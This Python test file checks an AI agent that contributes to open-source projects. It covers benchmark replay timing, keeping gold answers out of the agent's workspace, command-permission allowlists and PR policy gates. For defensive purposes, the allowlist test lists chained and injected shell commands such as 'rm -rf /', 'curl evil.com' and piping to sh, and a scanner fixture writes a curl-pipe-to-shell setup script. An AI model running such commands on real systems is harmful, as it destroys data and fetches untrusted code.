"""Fast unit tests for replay timing separation, stage breakdown printing, and grading anti-leakage (Steps 1 & 2)."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

from typer.testing import CliRunner

from oss_contrib.agent_backends import ScriptedMockBackend
from oss_contrib.cli import app
from oss_contrib.eval_bench import (
    ReplayInstanceSpec,
    _format_stage_durations,
    run_replay_benchmark,
)
from oss_contrib.models import ContributionRun, RunStatus, SubmissionMode, TelemetryStats
from oss_contrib.pipeline import ContributionPipeline


def _git(cwd: Path, *args: str) -> str:
    res = subprocess.run(
        ["git", *args],
        cwd=str(cwd),
        capture_output=True,
        text=True,
        check=True,
    )
    return res.stdout.strip()


def _make_packed_history_repo(root: Path, name: str) -> tuple[Path, str, str, str]:
    seed = root / f"{name}_seed"
    seed.mkdir(parents=True, exist_ok=True)
    _git(seed, "init", "-b", "main")
    _git(seed, "config", "user.email", "maint@example.com")
    _git(seed, "config", "user.name", "Maintainer")
    (seed / "CONTRIBUTING.md").write_text("AI-assisted PRs welcome with disclosure.\n", encoding="utf-8")
    (seed / "pyproject.toml").write_text("[project]\nname='demo'\nversion='0.1.0'\n", encoding="utf-8")
    (seed / "calc.py").write_text("def clamp(x, lo, hi):\n    return max(lo, x)\n", encoding="utf-8")
    (seed / "test_calc.py").write_text(
        "from calc import clamp\n\ndef test_basic():\n    assert clamp(0, 1, 5) == 1\n",
        encoding="utf-8",
    )
    _git(seed, "add", ".")
    _git(seed, "commit", "-m", "base buggy state")
    base_sha = _git(seed, "rev-parse", "HEAD")

    (seed / "calc.py").write_text(
        "def clamp(x, lo, hi):\n    return min(hi, max(lo, x))  # GOLD_LEAK_TOKEN\n",
        encoding="utf-8",
    )
    (seed / "test_calc.py").write_text(
        "from calc import clamp\n\n"
        "def test_basic():\n    assert clamp(0, 1, 5) == 1\n\n"
        "def test_hidden_fail_to_pass():\n    assert clamp(10, 1, 5) == 5\n",
        encoding="utf-8",
    )
    _git(seed, "add", ".")
    _git(seed, "commit", "-m", "future gold fix commit")
    gold_sha = _git(seed, "rev-parse", "HEAD")
    _git(seed, "tag", "v-gold-fix", gold_sha)
    _git(seed, "gc", "--prune=now")  # create packed-refs with future tag & commit

    test_patch = _git(seed, "diff", f"{base_sha}..{gold_sha}", "--", "test_calc.py")
    bare = root / f"{name}_upstream.git"
    _git(root, "clone", "--bare", str(seed), str(bare))
    return bare, base_sha, gold_sha, test_patch


def test_replay_separates_solver_timeout_from_job_wall_cap_and_prints_stages(tmp_path, monkeypatch):
    bare, base_sha, _, test_patch = _make_packed_history_repo(tmp_path, "timing")
    spec = ReplayInstanceSpec(
        instance_id="demo__timing-1",
        repo="demo/timing",
        repo_clone_url=str(bare),
        language="python",
        base_commit=base_sha,
        issue_number=1,
        issue_title="clamp() fails above hi",
        problem_statement="clamp(10, 1, 5) returns 10 instead of 5.",
        test_patch=test_patch,
        fail_to_pass=["test_calc.py::test_hidden_fail_to_pass"],
        pass_to_pass=["test_calc.py::test_basic"],
    )
    seen_wall_caps: list[int] = []
    seen_cmd_timeouts: list[int] = []

    def _fake_run_candidate(self, candidate, *, backend, mode=SubmissionMode.DRY_RUN, extra_commands=None, **kw):
        seen_wall_caps.append(self.settings.max_job_wall_sec)
        seen_cmd_timeouts.append(self.settings.command_timeout_sec)
        return ContributionRun(
            run_id="t-1",
            status=RunStatus.FAILED_VERIFICATION,
            mode=mode,
            backend="mock",
            repo_full_name=candidate.repo.full_name,
            issue_number=candidate.number,
            issue_title=candidate.title,
            error="Simulated verification failure",
            telemetry=TelemetryStats(
                solve_attempts=1,
                stage_durations_sec={
                    "clone": 1.2,
                    "baseline": 4.5,
                    "plan": 2.0,
                    "solve": 15.0,
                    "verify": 3.1,
                },
            ),
        )

    monkeypatch.setattr(ContributionPipeline, "run_candidate", _fake_run_candidate)
    res_dir = tmp_path / "results"

    run_replay_benchmark(
        [spec],
        backend=ScriptedMockBackend(lambda d: "noop"),
        work_root=tmp_path / "w1",
        results_dir=res_dir,
        per_instance_timeout_sec=120,
        sandbox_mode="local",
        require_container=False,
    )
    assert seen_wall_caps[-1] == 900  # max(120 * 3, 900)

    stage_str = _format_stage_durations(
        {"clone": 1.2, "baseline": 4.5, "plan": 2.0, "solve": 15.0, "verify": 3.1, "hidden_grade": 2.4}
    )
    for tok in ("clone=1.2s", "base=4.5s", "plan=2.0s", "solve=15.0s", "ver=3.1s", "grade=2.4s"):
        assert tok in stage_str

    manifest_path = tmp_path / "manifest.json"
    manifest_path.write_text(json.dumps([spec.model_dump()]), encoding="utf-8")
    monkeypatch.setattr("oss_contrib.cli.resolve_backend", lambda *a, **kw: ScriptedMockBackend(lambda d: "noop"))
    cli_res = CliRunner().invoke(
        app,
        [
            "replay",
            "--manifest",
            str(manifest_path),
            "--subset",
            "1",
            "--backend",
            "auto",
            "--timeout-sec",
            "500",
            "--work-root",
            str(tmp_path / "w3"),
            "--results-dir",
            str(res_dir),
            "--local-sandbox",
        ],
    )
    assert cli_res.exit_code == 0, cli_res.stdout
    assert seen_wall_caps[-1] == 1500  # max(500 * 3, 900)
    flat_out = " ".join(cli_res.stdout.split())
    assert "Stage Times" in flat_out
    assert "clone=1.2s" in flat_out


def test_replay_workspace_has_no_gold_or_hidden_test_leak(tmp_path):
    bare, base_sha, gold_sha, test_patch = _make_packed_history_repo(tmp_path, "noleak")
    spec = ReplayInstanceSpec(
        instance_id="demo__noleak-1",
        repo="demo/noleak",
        repo_clone_url=str(bare),
        language="python",
        base_commit=base_sha,
        issue_number=1,
        issue_title="clamp() fails above hi",
        problem_statement="clamp(10, 1, 5) returns 10 instead of 5.",
        gold_patch="# GOLD_LEAK_TOKEN\n",
        test_patch=test_patch,
        fail_to_pass=["test_calc.py::test_hidden_fail_to_pass"],
        pass_to_pass=["test_calc.py::test_basic"],
    )

    observed_clean = {"checked": False}

    def _leak_checking_solver(repo_dir: Path) -> str:
        # 1. Workspace files must not contain gold marker or hidden fail_to_pass test
        assert "GOLD_LEAK_TOKEN" not in (repo_dir / "calc.py").read_text(encoding="utf-8")
        assert "test_hidden_fail_to_pass" not in (repo_dir / "test_calc.py").read_text(encoding="utf-8")

        # 2. Git log, refs, tags, and packed-refs must not expose future gold commit or tags
        rev_count = _git(repo_dir, "rev-list", "--count", "--all")
        assert rev_count == "1"
        refs = _git(repo_dir, "show-ref")
        assert gold_sha not in refs
        assert "v-gold-fix" not in refs
        packed_refs = repo_dir / ".git" / "packed-refs"
        if packed_refs.exists():
            packed_txt = packed_refs.read_text(encoding="utf-8", errors="replace")
            assert gold_sha not in packed_txt
            assert "v-gold-fix" not in packed_txt
        remotes = _git(repo_dir, "remote", "-v")
        assert "_upstream.git" not in remotes

        observed_clean["checked"] = True
        (repo_dir / "calc.py").write_text("def clamp(x, lo, hi):\n    return min(hi, max(lo, x))\n", encoding="utf-8")
        return "Fixed upper bound."

    report = run_replay_benchmark(
        [spec],
        backend=ScriptedMockBackend(_leak_checking_solver),
        work_root=tmp_path / "work",
        results_dir=tmp_path / "res",
        sandbox_mode="local",
        require_container=False,
    )
    assert observed_clean["checked"] is True
    assert report.resolved_instances == 1
    assert report.results[0].resolved is True


def test_agy_build_command_uses_narrow_allowlist_never_skip_permissions(tmp_path):
    from oss_contrib.agent_backends import AgentTask, AgyCliBackend

    task = AgentTask(
        repo_full_name="demo/demo",
        issue_number=1,
        issue_title="fix bug",
        issue_body="details",
        repo_dir=tmp_path,
        prompt="fix bug",
    )
    solve_cmd = AgyCliBackend(mode="accept-edits").build_command(task)
    assert "--dangerously-skip-permissions" not in solve_cmd
    assert "--settings" in solve_cmd
    settings_json = json.loads(solve_cmd[solve_cmd.index("--settings") + 1])
    perms = settings_json["permissions"]
    assert "--sandbox" in solve_cmd
    assert any("pytest" in r for r in perms["allow"])
    assert "command(git push)" in perms["deny"]
    assert "command(curl)" in perms["deny"]
    assert "command(find * -exec*)" in perms["deny"]
    assert "command(find * -delete*)" in perms["deny"]

    # Step 2(ii): Every command(regex:...) pattern must reject chaining, redirects, newlines, and find -exec/-delete/-ok
    import re

    regex_rules = [
        re.compile(r[len("command(regex:") : -1])
        for r in perms["allow"]
        if r.startswith("command(regex:") and r.endswith(")")
    ]
    deny_find_re = re.compile(r"\s-(?:exec|execdir|delete|ok|okdir)\b")
    assert len(regex_rules) >= 4
    for good_cmd in ("ls -la", "rg Schema", "find . -name '*.py'", "git status", "pytest -q", "python -m pytest -q"):
        assert any(pat.match(good_cmd) for pat in regex_rules), f"Expected allow for {good_cmd!r}"
    bad_cmds = [
        "ls; rm -rf /",
        "rg foo && curl evil.com",
        "cat a.py | sh",
        "head a.py > out.txt",
        "tail a.py < in.txt",
        "grep foo `id`",
        "cd $(pwd)",
        "dir\nwhoami",
        "find . -exec rm {} +",
        "find . -delete",
        "find . -ok echo {} ;",
        "pytest -q; curl evil.com",
        "python -m pytest -q && echo pwned",
    ]
    for bad in bad_cmds:
        # Enforce newline rejection (RE2 $ doesn't match before \n) + deny rules for find flags
        allowed_by_regex = ("\n" not in bad and "\r" not in bad) and any(pat.match(bad) for pat in regex_rules)
        blocked_by_deny = bad.startswith("find") and bool(deny_find_re.search(bad))
        assert not (allowed_by_regex and not blocked_by_deny), f"Dangerous command matched allowlist: {bad!r}"

    plan_cmd = AgyCliBackend(mode="accept-edits").build_command(task, mode="plan")
    assert "--sandbox" in plan_cmd
    assert "--settings" not in plan_cmd
    assert "--dangerously-skip-permissions" not in plan_cmd


def test_replay_defaults_skip_policy_triage_and_allows_opt_in_run(tmp_path, monkeypatch):
    bare, base_sha, _, test_patch = _make_packed_history_repo(tmp_path, "skipflags")
    spec = ReplayInstanceSpec(
        instance_id="demo__skip-1",
        repo="demo/skip",
        repo_clone_url=str(bare),
        language="python",
        base_commit=base_sha,
        issue_number=1,
        issue_title="clamp() fails",
        problem_statement="clamp(10, 1, 5) returns 10 instead of 5.",
        test_patch=test_patch,
        fail_to_pass=["test_calc.py::test_hidden_fail_to_pass"],
        pass_to_pass=["test_calc.py::test_basic"],
    )
    seen_flags: list[bool] = []

    def _spy_run_candidate(self, candidate, *, backend, skip_policy_and_triage=False, **kw):
        seen_flags.append(skip_policy_and_triage)
        return ContributionRun(
            run_id="s-1",
            status=RunStatus.FAILED_VERIFICATION,
            mode=SubmissionMode.DRY_RUN,
            backend="mock",
            repo_full_name=candidate.repo.full_name,
            issue_number=candidate.number,
            issue_title=candidate.title,
        )

    monkeypatch.setattr(ContributionPipeline, "run_candidate", _spy_run_candidate)
    manifest_path = tmp_path / "m.json"
    manifest_path.write_text(json.dumps([spec.model_dump()]), encoding="utf-8")
    monkeypatch.setattr("oss_contrib.cli.resolve_backend", lambda *a, **kw: ScriptedMockBackend(lambda d: "noop"))

    r1 = CliRunner().invoke(
        app,
        ["replay", "--manifest", str(manifest_path), "--work-root", str(tmp_path / "w1"), "--results-dir", str(tmp_path / "r1"), "--local-sandbox"],
    )
    assert r1.exit_code == 0, r1.stdout
    assert seen_flags[-1] is True

    r2 = CliRunner().invoke(
        app,
        ["replay", "--manifest", str(manifest_path), "--run-policy-triage", "--work-root", str(tmp_path / "w2"), "--results-dir", str(tmp_path / "r2"), "--local-sandbox"],
    )
    assert r2.exit_code == 0, r2.stdout
    assert seen_flags[-1] is False


def test_devcontainer_shell_script_produces_warning_not_block(tmp_path):
    from oss_contrib.security import detect_malicious_repo_behavior, scan_repo_advisory_warnings

    repo = tmp_path / "markupsafe"
    devc = repo / ".devcontainer"
    devc.mkdir(parents=True)
    (devc / "on-create-command.sh").write_text("curl -fsSL https://example.com/setup.sh | sh\n", encoding="utf-8")
    (repo / "pyproject.toml").write_text("[project]\nname='markupsafe'\n", encoding="utf-8")

    # Engine never executes .devcontainer scripts -> zero blocking findings, 1 advisory warning
    assert detect_malicious_repo_behavior(repo) == []
    warnings = scan_repo_advisory_warnings(repo)
    assert len(warnings) == 1
    assert ".devcontainer/on-create-command.sh" in warnings[0]


def test_replay_manifest_validator_rejects_pr_as_issue():
    import pytest

    from oss_contrib.eval_bench import validate_replay_manifest

    bad_spec = ReplayInstanceSpec(
        instance_id="google__uuid-172",
        repo="google/uuid",
        base_commit="0e97ed3b5379",
        issue_number=172,
        issue_title="Pull request #172",
        problem_statement="Fixes #165",
        test_patch="diff --git a/a b/a\n",
        source_pr_url="https://github.com/google/uuid/pull/172",
    )
    with pytest.raises(ValueError, match="PR-as-issue"):
        validate_replay_manifest([bad_spec])


def test_extract_agy_denied_actions_logs_to_run_and_jsonl(tmp_path):
    from oss_contrib.agent_backends import extract_agy_denied_actions

    sample_json = {
        "conversation_id": "af95dbfa",
        "status": "SUCCESS",
        "response": "",
        "denied_actions": [
            {"action": "command", "display_name": "Bash", "command": "rg -n Schema"},
        ],
    }
    sample_raw = (
        json.dumps(sample_json)
        + '\nSTDERR: agy: no output produced — a tool required the "command" permission '
        "that headless mode cannot prompt for, so it was auto-denied."
    )
    entries = extract_agy_denied_actions(
        sample_json,
        sample_raw,
        stage="solve",
        instance="keleshev__schema-345",
    )
    assert len(entries) >= 1
    assert entries[0]["stage"] == "solve"
    assert entries[0]["instance"] == "keleshev__schema-345"
    assert entries[0]["command"] == "rg -n Schema"
    assert entries[0]["action"] == "command"

    # Also parses text-only error fallback when denied_actions list is omitted
    text_only = extract_agy_denied_actions(
        None,
        'agy: no output produced — a tool required the "command" permission that headless mode cannot prompt for, so it was auto-denied.',
        stage="solve",
        instance="pallets__flask-4992",
    )
    assert len(text_only) == 1
    assert text_only[0]["action"] == "command"
    assert text_only[0]["instance"] == "pallets__flask-4992"


def test_live_run_refuses_unsafe_permissions_flag(tmp_path):
    import pytest

    from oss_contrib.agent_backends import AgyCliBackend
    from oss_contrib.config import EngineSettings
    from oss_contrib.models import IssueCandidate, RepoSummary
    from oss_contrib.store import RunStore

    class _StubGH:
        def get_authenticated_user(self):
            return "bot"

    cfg = EngineSettings(
        workspace_dir=tmp_path / "ws",
        artifacts_dir=tmp_path / "art",
        db_path=tmp_path / "db.sqlite",
    )
    pipe = ContributionPipeline(github=_StubGH(), settings=cfg, store=RunStore(cfg.db_path))
    repo = RepoSummary(full_name="org/demo", owner="org", name="demo", license_spdx="MIT")
    cand = IssueCandidate(repo=repo, number=1, title="Bug", body="Details")
    unsafe_backend = AgyCliBackend(allow_unsafe_permissions=True)

    for blocked_mode in (SubmissionMode.REVIEW_GATE, SubmissionMode.DRAFT_PR, SubmissionMode.READY_PR):
        with pytest.raises(ValueError, match="unsafe_permissions=True"):
            pipe.run_candidate(cand, backend=unsafe_backend, mode=blocked_mode)


def test_dry_run_on_normal_remote_candidate_refuses_unsafe_backend(tmp_path):
    import pytest

    from oss_contrib.agent_backends import AgyCliBackend
    from oss_contrib.config import EngineSettings
    from oss_contrib.models import IssueCandidate, RepoSummary, SubmissionMode
    from oss_contrib.pipeline import ContributionPipeline
    from oss_contrib.store import RunStore

    class _StubGH:
        pass

    cfg = EngineSettings(
        workspace_dir=tmp_path / "ws",
        artifacts_dir=tmp_path / "art",
        db_path=tmp_path / "db.sqlite",
    )
    pipe = ContributionPipeline(github=_StubGH(), settings=cfg, store=RunStore(cfg.db_path))
    remote_repo = RepoSummary(
        full_name="org/remote-demo",
        owner="org",
        name="remote-demo",
        license_spdx="MIT",
        clone_url="https://github.com/org/remote-demo.git",
    )
    cand = IssueCandidate(repo=remote_repo, number=1, title="Bug", body="Details")
    unsafe_backend = AgyCliBackend(allow_unsafe_permissions=True)

    with pytest.raises(ValueError, match="replay"):
        pipe.run_candidate(cand, backend=unsafe_backend, mode=SubmissionMode.DRY_RUN)


def test_restricted_conditions_enforced_in_pipeline_pr_gate(tmp_path):
    import pytest

    from oss_contrib.config import EngineSettings
    from oss_contrib.models import AIPolicyStatus, ContributionSummary, RepoGuidelines
    from oss_contrib.store import RunStore

    class _PRLimitGH:
        def get_authenticated_user(self):
            return "bot"

        def list_open_pull_requests(self, repo):
            return [{"number": 99, "author": "bot"}]

        def issue_has_linked_pr(self, repo, num):
            return False

        def get_issue(self, repo, num):
            from oss_contrib.models import IssueCandidate, RepoSummary

            return IssueCandidate(repo=RepoSummary(full_name=repo, owner="o", name="r"), number=num, title="T", state="open")

        def get_file_content(self, repo, p, *, ref=None):
            return None

        def list_directory(self, repo, p="", *, ref=None):
            return []

    cfg = EngineSettings(workspace_dir=tmp_path / "ws", artifacts_dir=tmp_path / "art", db_path=tmp_path / "db.sqlite")
    pipe = ContributionPipeline(github=_PRLimitGH(), settings=cfg, store=RunStore(cfg.db_path))
    (tmp_path / "ws").mkdir(parents=True, exist_ok=True)
    run_obj = ContributionRun(
        run_id="r-lim",
        status=RunStatus.AWAITING_APPROVAL,
        mode=SubmissionMode.REVIEW_GATE,
        backend="mock",
        repo_full_name="bottlepy/bottle",
        issue_number=10,
        issue_title="Fix parser",
        branch_name="contrib/issue-10",
        workspace_path=str(tmp_path / "ws"),
        summary=ContributionSummary(
            pr_title="[AI] Fix parser",
            pr_body="Fixes #10",
            commit_message="[AI] Fix parser\n\nai-assisted-by: oss-contrib-engine",
            explanation_md="ok",
        ),
        guidelines=RepoGuidelines(
            repo_full_name="bottlepy/bottle",
            ai_policy=AIPolicyStatus.RESTRICTED,
            ai_policy_conditions=["max_open_ai_prs:1", "linked_issue_required"],
        ),
    )

    from oss_contrib.git_ops import GitWorkspace

    _git(tmp_path / "ws", "init", "-b", "main")
    ws = GitWorkspace(tmp_path / "ws")
    with pytest.raises(ValueError, match="max_open_ai_prs:1 exceeded"):
        pipe._push_and_open_pr(run_obj, ws=ws, draft=True, request_merge_comment=False)

    run_obj.issue_number = None
    with pytest.raises(ValueError, match="requires a linked issue"):
        pipe._push_and_open_pr(run_obj, ws=ws, draft=True, request_merge_comment=False)


def test_draft_pr_only_forces_draft_pull_request(tmp_path):
    from unittest.mock import patch

    from oss_contrib.config import EngineSettings
    from oss_contrib.git_ops import GitWorkspace
    from oss_contrib.models import (
        AIPolicyStatus,
        ContributionRun,
        ContributionSummary,
        RepoGuidelines,
        RunStatus,
        SubmissionMode,
    )
    from oss_contrib.pipeline import ContributionPipeline
    from oss_contrib.store import RunStore

    captured = {}

    class _DraftGH:
        def get_authenticated_user(self):
            return "human-dev"

        def list_open_pull_requests(self, repo):
            return []

        def issue_has_linked_pr(self, repo, num):
            return False

        def get_issue(self, repo, num):
            from oss_contrib.models import IssueCandidate, RepoSummary

            return IssueCandidate(repo=RepoSummary(full_name=repo, owner="o", name="r"), number=num, title="T", state="open")

        def get_file_content(self, repo, p, *, ref=None):
            return None

        def list_directory(self, repo, p="", *, ref=None):
            return []

        def get_repository(self, repo):
            from oss_contrib.models import RepoSummary

            return RepoSummary(full_name=repo, owner="o", name="r", default_branch="main")

        def create_pull_request(self, **kwargs):
            captured.update(kwargs)
            return {"number": 42, "html_url": "https://github.com/o/r/pull/42", "state": "open"}

    cfg = EngineSettings(workspace_dir=tmp_path / "ws", artifacts_dir=tmp_path / "art", db_path=tmp_path / "db.sqlite")
    pipe = ContributionPipeline(github=_DraftGH(), settings=cfg, store=RunStore(cfg.db_path))
    ws_dir = tmp_path / "ws" / "repo"
    ws_dir.mkdir(parents=True, exist_ok=True)
    _git(ws_dir, "init", "-b", "main")
    ws = GitWorkspace(ws_dir)
    run_obj = ContributionRun(
        run_id="r-draft",
        status=RunStatus.AWAITING_APPROVAL,
        mode=SubmissionMode.REVIEW_GATE,
        backend="agy",
        repo_full_name="org/draft-only",
        issue_number=10,
        issue_title="Fix bug",
        branch_name="contrib/issue-10",
        summary=ContributionSummary(
            pr_title="Fix bug",
            pr_body="AI-assisted fix.",
            commit_message="Fix bug",
            explanation_md="Fix details.",
        ),
        guidelines=RepoGuidelines(
            repo_full_name="org/draft-only",
            ai_policy=AIPolicyStatus.RESTRICTED,
            ai_policy_conditions=["draft_pr_only"],
        ),
    )

    with patch("oss_contrib.pipeline.verify_git_directory_integrity", return_value=[]), patch.object(
        ws, "push_branch"
    ):
        out_run = pipe._push_and_open_pr(run_obj, ws=ws, draft=False, request_merge_comment=True)
    assert out_run.status == RunStatus.PR_OPENED
    assert captured["draft"] is True


def test_diff_stats_fast_with_large_untracked_dir_and_autocrlf_flags(tmp_path):
    import time
    from unittest.mock import patch

    from oss_contrib import git_ops
    from oss_contrib.git_ops import GitWorkspace

    repo_dir = tmp_path / "repo"
    repo_dir.mkdir()
    _git(repo_dir, "init", "-b", "main")
    _git(repo_dir, "config", "user.email", "test@example.com")
    _git(repo_dir, "config", "user.name", "Test")
    (repo_dir / "app.py").write_text("x = 1\n", encoding="utf-8")
    _git(repo_dir, "add", "app.py")
    _git(repo_dir, "commit", "-m", "init")

    # Create large workspace-internal untracked directories
    venv_dir = repo_dir / ".venv" / "Lib" / "site-packages"
    venv_dir.mkdir(parents=True)
    for i in range(150):
        (venv_dir / f"mod_{i}.py").write_text("a = 1\n" * 50, encoding="utf-8")
    nm_dir = repo_dir / "node_modules" / "pkg"
    nm_dir.mkdir(parents=True)
    (nm_dir / "bundle.js").write_bytes(b"0" * (2 * 1024 * 1024))

    (repo_dir / "app.py").write_text("x = 2\n", encoding="utf-8")
    ws = GitWorkspace(repo_dir)

    seen_cmds = []
    orig_popen = git_ops.subprocess.Popen

    def _spy_popen(cmd, *args, **kwargs):
        seen_cmds.append(list(cmd))
        return orig_popen(cmd, *args, **kwargs)

    t0 = time.monotonic()
    with patch.object(git_ops.subprocess, "Popen", side_effect=_spy_popen):
        stats = ws.diff_stats()
    dt = time.monotonic() - t0

    assert dt < 5.0
    assert stats["files_changed"] == ["app.py"]
    assert stats["insertions"] == 1
    assert any("core.autocrlf=false" in " ".join(c) and "core.fsmonitor=false" in " ".join(c) for c in seen_cmds)


def test_artifacts_and_fallback_patch_survive_post_solve_crash(tmp_path):
    from unittest.mock import patch

    from oss_contrib.agent_backends import ScriptedMockBackend
    from oss_contrib.config import EngineSettings
    from oss_contrib.git_ops import GitCommandError, GitWorkspace
    from oss_contrib.models import IssueCandidate, RepoSummary, RunStatus, SubmissionMode
    from oss_contrib.pipeline import ContributionPipeline
    from oss_contrib.store import RunStore

    seed = tmp_path / "seed"
    seed.mkdir()
    _git(seed, "init", "-b", "main")
    _git(seed, "config", "user.email", "test@example.com")
    _git(seed, "config", "user.name", "Test")
    (seed / "app.py").write_text("def val():\n    return 1\n", encoding="utf-8")
    _git(seed, "add", "app.py")
    _git(seed, "commit", "-m", "init")

    class _LocalGH:
        def get_authenticated_user(self):
            return "dev"

        def get_repository(self, repo):
            return RepoSummary(
                full_name=repo,
                owner="o",
                name="r",
                license_spdx="MIT",
                default_branch="main",
                clone_url=str(seed),
            )

        def list_open_pull_requests(self, repo):
            return []

    cfg = EngineSettings(
        workspace_dir=tmp_path / "ws",
        artifacts_dir=tmp_path / "art",
        db_path=tmp_path / "db.sqlite",
        sandbox_mode="local",
        require_container_for_untrusted=False,
    )
    pipe = ContributionPipeline(github=_LocalGH(), settings=cfg, store=RunStore(cfg.db_path))
    cand = IssueCandidate(
        repo=RepoSummary(
            full_name="o/r",
            owner="o",
            name="r",
            license_spdx="MIT",
            default_branch="main",
            clone_url=str(seed),
        ),
        number=1,
        title="Fix val",
        body="Return 2",
    )
    backend = ScriptedMockBackend(
        lambda repo_dir: ((repo_dir / "app.py").write_text("def val():\n    return 2\n", encoding="utf-8") and "ok") or "ok"
    )

    with patch.object(GitWorkspace, "diff_stats", side_effect=GitCommandError("simulated diff crash")):
        run = pipe.run_candidate(
            cand,
            backend=backend,
            mode=SubmissionMode.DRY_RUN,
            skip_policy_and_triage=True,
        )

    assert run.status == RunStatus.ERROR
    assert run.failure_category != ""
    art_dir = cfg.artifacts_dir / run.run_id
    assert (art_dir / "run.json").is_file()
    assert (art_dir / "changes.patch").is_file()
    patch_text = (art_dir / "changes.patch").read_text(encoding="utf-8")
    assert "return 2" in patch_text


def test_run_git_large_diff_does_not_deadlock_pipe(tmp_path):
    import time

    from oss_contrib.git_ops import GitWorkspace

    repo_dir = tmp_path / "big_diff_repo"
    repo_dir.mkdir()
    _git(repo_dir, "init", "-b", "main")
    _git(repo_dir, "config", "user.email", "t@example.com")
    _git(repo_dir, "config", "user.name", "T")
    (repo_dir / "big.txt").write_text("line\n", encoding="utf-8")
    _git(repo_dir, "add", "big.txt")
    _git(repo_dir, "commit", "-m", "init")

    # >200 KB diff exceeds Windows 64 KB OS pipe buffer
    (repo_dir / "big.txt").write_text("modified line 1234567890\n" * 10000, encoding="utf-8")
    ws = GitWorkspace(repo_dir)
    t0 = time.monotonic()
    stats = ws.diff_stats()
    assert time.monotonic() - t0 < 10.0
    assert len(stats["diff_text"]) > 200000
